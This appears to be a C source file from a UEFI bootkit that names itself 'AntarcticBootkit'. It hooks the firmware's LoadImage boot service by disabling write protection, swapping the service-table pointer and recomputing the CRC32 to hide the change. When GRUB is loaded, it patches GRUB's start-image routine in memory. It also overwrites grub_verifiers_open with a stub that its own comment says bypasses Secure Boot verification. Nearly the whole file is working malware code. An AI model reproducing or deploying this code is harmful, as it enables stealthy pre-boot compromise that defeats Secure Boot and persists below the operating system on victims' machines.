// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------



/**
	@file

	Hooks Load Image
**/



// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------
// START -> LIBRARIES -------------------------------------------------------------------------------------------------------------------------



// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Uefi.h
// Root include file for Mde Package UEFI, UEFI_APPLICATION type modules. This is the include file for any module of type UEFI and UEFI_APPLICATION. Uefi modules only use types defined via this include file and can be ported easily to any environment.
#include <Uefi.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiBootServicesTableLib.h
// Provides a service to retrieve a pointer to the EFI Boot Services Table. Only available to DXE and UEFI module types.
#include <Library/UefiBootServicesTableLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/UefiLib.h
// Provides library functions for common UEFI operations. Only available to DXE and UEFI module types. The UEFI Library provides functions and macros that simplify the development of UEFI Drivers and UEFI Applications. These functions and macros help manage EFI events, build simple locks utilizing EFI Task Priority Levels (TPLs), install EFI Driver Model related protocols, manage Unicode string tables for UEFI Drivers, and print messages on the console output and standard error devices.
#include <Library/UefiLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/SynchronizationLib.h
// Provides synchronization functions.
#include <Library/SynchronizationLib.h>

// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/DevicePathLib.h
// Provides library functions to construct and parse UEFI Device Paths. This library provides defines, macros, and functions to help create and parse EFI_DEVICE_PATH_PROTOCOL structures.
#include <Library/DevicePathLib.h>



// START -> PROTOCOLS -------------------------------------------------------------------------------------------------------------------------
// START -> PROTOCOLS -------------------------------------------------------------------------------------------------------------------------



// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Protocol/LoadedImage.h
// UEFI 2.0 Loaded image protocol definition. Every EFI driver and application is passed an image handle when it is loaded. This image handle will contain a Loaded Image Protocol.
#include <Protocol/LoadedImage.h>



// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------
// START -> LOCAL -----------------------------------------------------------------------------------------------------------------------------



#include <Modules/Module0_PreBoot/Functions/Utils/Utils03Debug.h>
#include <Modules/Module1_Boot/Utils/Utils01Registers.h>
#include <Modules/Module1_Boot/Utils/Utils06Hooks.h>
#include <Modules/Module1_Boot/Utils/Utils07Signatures.h>
#include <Modules/Module1_Boot/Hooks/Hooks01Boot.h>
#include <Modules/Module1_Boot/Hooks/Hooks03Linux01Grub.h>



// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------
// START -> FUNCTIONS -------------------------------------------------------------------------------------------------------------------------



/**
	@brief          Hooks a service table pointer, replacing its original function with a new one.
	@details        This function modifies an entry in the EFI service table. It replaces the existing function pointed to by ServiceTableFunction with a new function provided by NewFunction. Additionally, it returns the address of the original function to allow for later restoration if needed.


	@param[in]      ServiceTableHeader          A pointer to the EFI service table header. This header is updated as part of the hooking process.
	@param[in]      ServiceTableFunction        A double reference to the EFI service table function. This argument is expected to point to the function to be replaced.
	@param[in]      NewFunction                 A pointer to the new function that will replace the existing function in the EFI service table.


	@retval         VOID*                       Returns a pointer to the original function that was in the service table before the modification.
**/
VOID*
Boot_HooksLoadImage_HookServiceTablePointer(
	IN              EFI_TABLE_HEADER            *ServiceTableHeader,
	IN              VOID                        **ServiceTableFunction,
	IN              VOID                        *NewFunction
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Hello
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookServiceTablePointer) - Hello\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables
	BOOLEAN WpEnabled;


	// ---------------------------------------------------------------------------------------------------------------------
	// Raise TPL
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookServiceTablePointer) - Raise TPL\r\n");


	// Raises a task’s priority level and returns its previous level.
	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-raisetpl
	EFI_TPL Tpl = gBS->RaiseTPL(TPL_HIGH_LEVEL);


	// ---------------------------------------------------------------------------------------------------------------------
	// Disable write protection
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookServiceTablePointer) - Disable write protection\r\n");

	Boot_UtilsRegisters_DisableWriteProtection(&WpEnabled);


	// ---------------------------------------------------------------------------------------------------------------------
	// Exchange the service table pointer
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookServiceTablePointer) - Exchange the service table pointer\r\n");


	// Performs an atomic compare exchange operation on a pointer value. Performs an atomic compare exchange operation on the pointer value specified by Value. If Value is equal to CompareValue, then Value is set to ExchangeValue and CompareValue is returned. If Value is not equal to CompareValue, then Value is returned. The compare exchange operation must be performed using MP safe mechanisms.
	// https://github.com/tianocore/edk2/blob/master/MdePkg/Include/Library/SynchronizationLib.h#L269
	VOID* OriginalFunction = InterlockedCompareExchangePointer(ServiceTableFunction, *ServiceTableFunction, NewFunction);


	// ---------------------------------------------------------------------------------------------------------------------
	// Update CRC32 in the service table header
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookServiceTablePointer) - Update CRC32 in the service table header\r\n");

	ServiceTableHeader->CRC32 = 0;

	// Computes and returns a 32-bit CRC for a data buffer.
	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-calculatecrc32
	gBS->CalculateCrc32((UINT8*)ServiceTableHeader, ServiceTableHeader->HeaderSize, &ServiceTableHeader->CRC32);


	// ---------------------------------------------------------------------------------------------------------------------
	// Enable write protection
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookServiceTablePointer) - Enable write protection\r\n");

	Boot_UtilsRegisters_EnableWriteProtection(WpEnabled);


	// ---------------------------------------------------------------------------------------------------------------------
	// Restore TPL
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookServiceTablePointer) - Restore TPL\r\n");

	// Restores a task’s priority level to its previous value.
	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-restoretpl
	gBS->RestoreTPL(Tpl);


	// ---------------------------------------------------------------------------------------------------------------------
	// Bye
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookServiceTablePointer) - Bye\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return OriginalFunction;
}



/**
	@brief          Hooks and processes the Boot Service's LoadImage function.
	@details        This function serves as a custom hook for UEFI's LoadImage function. It performs additional processing before calling the original LoadImage function.


	@param[in]      BootPolicy                  Indicates the policy for loading the image. If TRUE, the image is loaded as a boot option; otherwise, it is loaded without boot option.
	@param[in]      ParentImageHandle           The handle of the image that is loading this image.
	@param[in]      DevicePath                  The pointer to the device path of the image.
	@param[in]      SourceBuffer                If not NULL, a pointer to the memory location containing a copy of the image to be loaded.
	@param[in]      SourceSize                  The size in bytes of SourceBuffer.
	@param[out]     ImageHandle                 The pointer where the handle of the loaded image will be returned.


	@retval         EFI_SUCCESS                 The image is successfully loaded.
	@retval         other                       An error occurred.
**/
EFI_STATUS
Boot_HooksLoadImage_HookgBSLoadImage(
	IN              BOOLEAN                     BootPolicy,
	IN              EFI_HANDLE                  ParentImageHandle,
	IN              EFI_DEVICE_PATH_PROTOCOL    *DevicePath,
	IN              VOID                        *SourceBuffer OPTIONAL,
	IN              UINTN                       SourceSize,
	OUT             EFI_HANDLE                  *ImageHandle
)
{
	// ---------------------------------------------------------------------------------------------------------------------
	// Hello
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - Hello\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Variables
	EFI_STATUS Status;
	EFI_LOADED_IMAGE_PROTOCOL *LoadedImage = NULL;


	// ---------------------------------------------------------------------------------------------------------------------
	// Call original LoadImage function
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - Call original LoadImage function\r\n");

	Status = Global_UtilsHooks_OriginalFunction_Uefi_BootServicesLoadImage(BootPolicy, ParentImageHandle, DevicePath, SourceBuffer, SourceSize, ImageHandle);

	// Failed
	if (EFI_ERROR(Status) || *ImageHandle == NULL)
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - Global_UtilsHooks_OriginalFunction_Uefi_BootServicesLoadImage failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Get loaded image info
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - Get loaded image info\r\n");

	// Queries a handle to determine if it supports a specified protocol. If the protocol is supported by the handle, it opens the protocol on behalf of the calling agent. This is an extended version of the EFI boot service EFI_BOOT_SERVICES.HandleProtocol().
	// https://uefi.org/specs/UEFI/2.11/07_Services_Boot_Services.html#efi-boot-services-openprotocol
	Status = gBS->OpenProtocol(*ImageHandle, &gEfiLoadedImageProtocolGuid, (VOID**)&LoadedImage, gImageHandle, NULL, EFI_OPEN_PROTOCOL_GET_PROTOCOL);
	LoadedImage->ParentHandle = NULL;

	// Failed
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - gBS->OpenProtocol [gEfiLoadedImageProtocolGuid] failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Image info
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - Image info\r\n");
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - FilePath = %llx\r\n", LoadedImage->FilePath);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - Text = %s\r\n", ConvertDevicePathToText(LoadedImage->FilePath, TRUE, TRUE));
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - ImageBase = %llx\r\n", LoadedImage->ImageBase);
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - ImageSize = %llx\r\n", LoadedImage->ImageSize);


	// ---------------------------------------------------------------------------------------------------------------------
	// Image loaded in memory
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - The bootloader image has been successfully loaded into memory. At this stage, execution has not yet been transferred to the image entry point.\r\n");
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - This means we can safely inspect or hook functions inside the image before handing over control.\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Patch Boot
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - Patch Boot\r\n");

	// Store the address of our hook function so it can be referenced globally during trampoline resolution
	Global_UtilsHooks_HookAddress_Grubx64_GrubEfiStartImage = (VOID*)&Boot_HooksLinuxGrub_GrubEfiStartImage;

	// Locate the grub_efi_start_image signature within the loaded GRUB image and patch it in-place, saving the original bytes and redirecting execution to our hook function
	Status = Boot_HooksBoot_PatchBootloader(LoadedImage->ImageBase, LoadedImage->ImageSize, Global_UtilsSignatures_Signature_Grubx64_GrubEfiStartImage, sizeof(Global_UtilsSignatures_Signature_Grubx64_GrubEfiStartImage), &Global_UtilsHooks_OriginalPointer_Grubx64_GrubEfiStartImage, Global_UtilsHooks_BackupBytes_Grubx64_GrubEfiStartImage, (VOID*)Boot_HooksLinuxGrub_GrubEfiStartImage);

	// Failed
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - FunctionLocal_PatchBootloader failed: %r (%llx).\r\n", Status, Status);
		return Status;
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Patch grub_verifiers_open with inline patch: mov rax,rdi (48 89 F8); ret (C3); nop padding
	// grub_verifiers_open must return its first argument (rdi) on success, replacing the prologue with mov rax,rdi; ret makes the function unconditionally satisfy the GRUB verifier contract without performing any actual verification, bypassing Secure Boot enforcement at the GRUB level
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - Patching grubx64 >> grub_verifiers_open\r\n");

	Status = Boot_HooksBoot_PatchBootloaderInline(LoadedImage->ImageBase, LoadedImage->ImageSize, Global_UtilsSignatures_Signature_Grubx64_GrubVerifiersOpen, sizeof(Global_UtilsSignatures_Signature_Grubx64_GrubVerifiersOpen), &Global_UtilsHooks_OriginalPointer_Grubx64_GrubVerifiersOpen, Global_UtilsHooks_BackupBytes_Grubx64_GrubVerifiersOpen, Global_UtilsHooks_InlinePatch_ReturnRdi, sizeof(Global_UtilsHooks_InlinePatch_ReturnRdi));

	// Failed
	if (EFI_ERROR(Status))
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[FAIL] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - grubx64 >> grub_verifiers_open patch failed: %r (%llx)\r\n", Status, Status);
	}
	else
	{
		PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - grubx64 >> grub_verifiers_open patched at %p\r\n", Global_UtilsHooks_OriginalPointer_Grubx64_GrubVerifiersOpen);
	}


	// ---------------------------------------------------------------------------------------------------------------------
	// Bye
	PreBoot_UtilsDebug_DebuggingAndPrintingAndLogging(L"[INFO] AntarcticBootkit -> Boot [Hooks/LoadImage.c] (HookgBSLoadImage) - Bye\r\n");


	// ---------------------------------------------------------------------------------------------------------------------
	// Return
	return EFI_SUCCESS;
}



// --------------------------------------------------------------------------------------------------------------------------------------------
// --------------------------------------------------------------------------------------------------------------------------------------------
